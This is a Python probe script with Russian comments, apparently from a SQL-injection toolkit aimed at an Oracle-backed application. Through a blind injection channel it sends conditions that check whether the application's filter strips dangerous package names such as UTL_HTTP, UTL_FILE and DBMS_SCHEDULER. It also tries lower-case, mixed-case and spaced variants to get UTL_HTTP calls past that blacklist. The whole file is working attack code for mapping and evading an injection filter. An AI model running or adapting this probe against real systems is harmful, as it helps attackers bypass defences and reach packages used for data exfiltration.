"""Чёрный список имён пакетов в фильтре приложения (F-14).

Наблюдение: `DBMS_RANDOM.VALUE`, `DBMS_UTILITY.GET_HASH_VALUE` и `UTL_RAW`
из слота инъекции вызываются, а обе функции `UTL_HTTP` — нет. Отличие не в
механике вызова (она работает), а в самом имени пакета. Значит приложение
вырезает из значения инъекции не только символы, но и **имена опасных
пакетов**.

Проверяется это так: если из вставленного литерала вырезали `UTL_HTTP`, то
`LENGTH('UTL_HTTP')` вернёт не 8. Тот же приём — на каждый пакет.

Заодно проверяется обход регистром: Oracle не различает регистр идентификаторов,
поэтому `utl_http.urlencode` — тот же пакет. Если фильтр режет только
прописную форму, нижний регистр даёт вызов.

Запуск: python3 tools/grp/pkg_filter_probe.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'pkg_filter.json')

PROBES = [
    ('длина литерала UTL_HTTP (прописными)',
     "LENGTH('UTL_HTTP')=8"),
    ('длина литерала utl_http (строчными)',
     "LENGTH('utl_http')=8"),
    ('длина литерала UTL_FILE',
     "LENGTH('UTL_FILE')=8"),
    ('длина литерала DBMS_UTILITY',
     "LENGTH('DBMS_UTILITY')=12"),
    ('длина литерала DBMS_RANDOM',
     "LENGTH('DBMS_RANDOM')=11"),
    ('длина литерала UTL_RAW',
     "LENGTH('UTL_RAW')=7"),
    ('длина литерала DBMS_SCHEDULER',
     "LENGTH('DBMS_SCHEDULER')=16"),
    ('вызов UTL_HTTP строчными',
     "utl_http.urlencode('ab') IS NOT NULL"),
    ('вызов UTL_HTTP со смешанным регистром',
     "Utl_Http.UrlEncode('ab') IS NOT NULL"),
    ('вызов UTL_HTTP с разделителем точка в другом месте',
     "UTL_HTTP . URLENCODE('ab') IS NOT NULL"),
    ('вызов DBMS_UTILITY (контроль: пакет не режется)',
     "DBMS_UTILITY.GET_HASH_VALUE('a',1,1) IS NOT NULL"),
    ('вызов UTL_RAW (контроль: пакет не режется)',
     "UTL_RAW.LENGTH(UTL_RAW.CAST_TO_RAW('a'))=1"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Если длина литерала отличается от ожидаемой, значит имя '
                 'пакета вырезано из значения инъекции.'),
        'probes': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        value = probe(cond)
        state['probes'].append({'probe': title, 'result': value})
        log('%-54s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
        save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
